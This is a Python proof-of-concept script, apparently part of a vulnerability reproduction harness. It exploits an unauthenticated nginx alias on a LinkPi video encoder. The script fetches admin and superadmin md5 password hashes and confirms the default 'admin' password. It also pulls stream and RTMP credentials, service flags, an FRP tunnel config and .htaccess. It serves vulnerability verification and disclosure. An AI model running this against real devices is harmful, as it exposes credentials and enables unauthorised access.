#!/usr/bin/env python3
"""VULN-nginx-config-alias-disclosure - LinkPi C3531DV200 20260930 unauthenticated
sensitive configuration disclosure through nginx `location /config/` alias.

/usr/nginx/conf/web.conf:
    location /config/ {
        alias /link/config/;
    }
    location /files/ { alias /root/usb/; autoindex on; ... }
    location /usb/   { alias /root/usb/; autoindex on; ... }
    location /res/   { alias /link/res/; autoindex on; ... }
    location /timezone/ { alias /link/config/misc/timezone/; autoindex on; ... }

The alias maps the whole /link/config directory to the public web port with no
authentication (the UI pages are gated by link/session.php, but these static
locations are not).  Anyone who can reach port 80 can fetch:

  * /config/passwd.json   - the admin and superadmin md5 password hashes
                            (offline-crackable; md5("admin") == admin hash)
  * /config/config.json   - full encoder/stream configuration (RTSP/SRT/RTMP
                            credentials, stream urls, push destinations)
  * /config/service.json  - enabled services (telnet/ssh/onvif/ndi/...)
  * /config/misc/receiver.json - RTMP publish/play uname+passwd, SRT params
  * /config/rproxy/frpc.ini    - FRP tunnel configuration
  * /.htaccess            - internal nginx rewrite rule (auth scheme)

Directory listing itself is disabled (GET /config/ -> 403) but every known
file name is served directly.  `/files/`, `/usb/`, `/res/`, `/timezone/` are
unauthenticated JSON autoindex locations (recordings directory /root/usb is
empty in this lab -- no USB disk attached).

Every request carries X-Repro-Nonce (environment REPRO_NONCE).

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
"""
import argparse
import hashlib
import json
import os
import re
import sys
import time
import traceback
import urllib.error
import urllib.request

MD5_HEX = re.compile(r"^[0-9a-f]{32}$")


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    """Return (status, headers_dict, body_text). Never raises; no proxy; carries nonce."""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    checks = Checks()
    evidence_parts = []

    # 1. control: PHP pages are behind the session gate
    st, hdrs, body = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php redirects to /login.php (session gate exists)",
               st in (301, 302, 303, 307) and "login.php" in loc,
               "HTTP %s Location=%r" % (st, loc))

    # 2. control: nginx does not allow directory listing of /config/
    st, hdrs, body = http_request(base + "/config/")
    checks.add("control: GET /config/ (directory listing) -> 403",
               st == 403, "HTTP %s body=%r" % (st, body.strip()[:80]))

    # 3. TRIGGER: unauthenticated read of the password hash file
    st, hdrs, body = http_request(base + "/config/passwd.json")
    users = {}
    try:
        arr = json.loads(body)
        for it in arr:
            users[str(it.get("name"))] = str(it.get("passwd"))
    except Exception:
        pass
    hashes_ok = (st == 200
                 and MD5_HEX.match(users.get("admin", "")) is not None
                 and MD5_HEX.match(users.get("superadmin", "")) is not None
                 and hashlib.md5(b"admin").hexdigest() == users.get("admin"))
    checks.add("trigger: GET /config/passwd.json -> 200 md5 hashes of admin + superadmin",
               hashes_ok,
               "HTTP %s users=%s (md5(admin)=%s matches admin hash)" % (
                   st, sorted(users.keys()), hashlib.md5(b"admin").hexdigest()))
    if hashes_ok:
        evidence_parts.append("GET /config/passwd.json -> %s" % json.dumps(users, sort_keys=True))

    # 4. full device configuration (stream credentials, push destinations)
    st, hdrs, body = http_request(base + "/config/config.json")
    cfg_ok = (st == 200 and len(body) > 20000
              and re.search(r'"passwd"\s*:\s*"', body) is not None
              and '"rtsp"' in body)
    checks.add("trigger: GET /config/config.json -> 200 full encoder/stream config with credentials",
               cfg_ok, "HTTP %s bytes=%d" % (st, len(body)))
    if cfg_ok:
        evidence_parts.append("GET /config/config.json %d bytes" % len(body))

    # 5. service.json: which services are exposed
    st, hdrs, body = http_request(base + "/config/service.json")
    svc_ok = st == 200 and '"telnet"' in body and '"ssh"' in body
    checks.add("trigger: GET /config/service.json -> 200 service flags",
               svc_ok, "HTTP %s body=%r" % (st, body.strip()[:120]))

    # 6. receiver.json: rtmp uname/passwd + srt parameters
    st, hdrs, body = http_request(base + "/config/misc/receiver.json")
    rcv_ok = st == 200 and '"rtmp"' in body and '"uname"' in body and '"passwd"' in body
    checks.add("trigger: GET /config/misc/receiver.json -> 200 rtmp/srt receiver config",
               rcv_ok, "HTTP %s body=%r" % (st, body.strip()[:120]))

    # 7. rproxy/frpc.ini: tunneling configuration
    st, hdrs, body = http_request(base + "/config/rproxy/frpc.ini")
    frp_ok = st == 200 and "[common]" in body and "server_addr" in body
    checks.add("trigger: GET /config/rproxy/frpc.ini -> 200 frp tunnel config",
               frp_ok, "HTTP %s body=%r" % (st, body.strip()[:120]))

    # 8. hidden webroot files (nginx static, no deny rule)
    st, hdrs, body = http_request(base + "/.htaccess")
    ht_ok = st == 200 and "rewrite" in body and "verify=true" in body
    checks.add("trigger: GET /.htaccess -> 200 internal auth rewrite rule",
               ht_ok, "HTTP %s body=%r" % (st, body.strip()[:120]))

    # 9. unauthenticated autoindex locations
    listings = {}
    for p in ("/files/", "/usb/", "/res/", "/timezone/"):
        s2, _, b2 = http_request(base + p)
        listings[p] = (s2, b2.strip().startswith("["))
    li_ok = all(v[0] == 200 and v[1] for v in listings.values())
    checks.add("trigger: GET /files/ /usb/ /res/ /timezone/ -> 200 JSON autoindex (no auth)",
               li_ok, "%r" % listings)

    # 10. source attestation: PHP-side REMOTE_ADDR is not loopback.
    #     Local::get_net_state only checks $_SERVER['REMOTE_ADDR'] === '127.0.0.1'
    #     (this probe is a source-address oracle, not the vulnerable endpoint).
    st, hdrs, body = http_request(base + "/link/Local/get_net_state")
    src_ok = st == 200 and ("仅限本地调用" in body or "localhost only" in body)
    checks.add("source: PHP sees a non-loopback client address (Remote::get_net_state refuses)",
               src_ok, "HTTP %s body=%r" % (st, body.strip()[:120]))
    if src_ok:
        evidence_parts.append("PHP-side client address is non-loopback (Local::get_net_state refused)")

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or
               "nginx /config/ alias exposes /link/config (password hashes + device config) unauthenticated")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
